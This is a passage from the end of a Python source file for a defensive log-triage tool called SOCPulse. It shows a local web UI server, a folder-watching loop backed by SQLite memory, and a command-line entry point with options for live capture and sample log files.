                    self._send_json(cur.get_snapshot())
                else:
                    self._send_json(cur.get_snapshot())
                return

            self.send_error(404)

        def log_message(self, format, *args):
            return

    return SOCPulseHandler


def serve_web_ui(
    auth_log: Path,
    win_log: Path,
    web_log: Path,
    live_host: bool,
    live_limit: int,
    output_dir: Path,
    tail_file: Optional[Path] = None,
    watch_dir: Optional[Path] = None,
    host: str = "127.0.0.1",
    port: int = 8765,
):
    handler = make_web_handler(auth_log, win_log, web_log, live_host, live_limit, output_dir, tail_file=tail_file, watch_dir=watch_dir)
    server = ThreadingHTTPServer((host, port), handler)
    print(f"SOCPulse Local Workbench running at http://{host}:{port}/  (Ctrl+C to stop)")
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\nShutting down SOCPulse Web Workbench.")
    finally:
        server.server_close()


def watch_folder_cli(folder: Path, output_dir: Path, interval: float = 4.0, once: bool = False):
    memory = SOCMemoryStore(output_dir / "socpulse_memory.db")

    def _cb(fp: Path, chunk: str, start_line: int) -> Dict[str, Any]:
        return run_triage(uploaded_files=[(str(fp), chunk)], output_dir=output_dir, memory=memory, start_line=start_line)

    mon = FolderMonitor(folder, memory, _cb, poll_interval=interval)
    print(f"[*] Watching folder: {mon.folder} (SQLite memory: {memory.db_path})")
    try:
        while True:
            snap = mon.scan_once()
            print(json.dumps({
                "scanned_at": snap["scanned_at"],
                "files_monitored": snap["files_monitored"],
                "new_events": snap["new_events_this_cycle"],
                "new_alerts": snap["new_alerts_this_cycle"],
                "recent_anomalies": snap["recent_anomalies"][:5],
            }, indent=2))
            if once:
                break
            time.sleep(interval)
    except KeyboardInterrupt:
        print("\n[*] Folder monitor stopped.")


def main():
    parser = argparse.ArgumentParser(description="SOCPulse Real-Time Log Triage, Upload, Folder Watcher & Memory Engine")
    parser.add_argument("--live", action="store_true", help="Capture and analyze live local host logs/sockets/processes")
    parser.add_argument("--limit", type=int, default=300, help="Lines to capture from journal/auth")
    parser.add_argument("--tail", type=Path, default=None, help="Optional single log file to include in live triage")
    parser.add_argument("--files", nargs="+", type=Path, default=None, help="Analyze one or more arbitrary log file paths")
    parser.add_argument("--watch-dir", type=Path, default=None, help="Continuously monitor a log folder with persistent SQLite memory")
    parser.add_argument("--once", action="store_true", help="With --watch-dir, scan folder once cleanly and exit")
    parser.add_argument("--interval", type=float, default=4.0, help="Folder polling interval in seconds (default: 4)")
    parser.add_argument("--auth", type=Path, default=BASE_DIR / "samples" / "linux_auth.log")
    parser.add_argument("--win", type=Path, default=BASE_DIR / "samples" / "windows_events.jsonl")
    parser.add_argument("--web", type=Path, default=BASE_DIR / "samples" / "web_access.log")
    parser.add_argument("--out", type=Path, default=BASE_DIR / "output")
    parser.add_argument("--web-ui", action="store_true", help="Start built-in zero-dependency Web Workbench")
    parser.add_argument("--port", type=int, default=8765)
    args = parser.parse_args()

    if args.web_ui:
        serve_web_ui(
            auth_log=args.auth,
            win_log=args.win,
            web_log=args.web,
            live_host=args.live,
            live_limit=args.limit,
            output_dir=args.out,
            tail_file=args.tail,
            watch_dir=args.watch_dir,
            port=args.port,
        )
        return

    if args.watch_dir:
        watch_folder_cli(args.watch_dir, args.out, interval=args.interval, once=args.once)
        return

    summary = run_triage(
        auth_log=args.auth,
        win_log=args.win,
        web_log=args.web,
        live_host=args.live,
        live_limit=args.limit,
        tail_file=args.tail,
        extra_files=args.files,
        output_dir=args.out,
    )
    clean = {k: v for k, v in summary.items() if k not in ("alerts_detail", "incidents_detail", "recent_events", "sockets", "processes")}
    print(json.dumps(clean, indent=2))


if __name__ == "__main__":
    main()
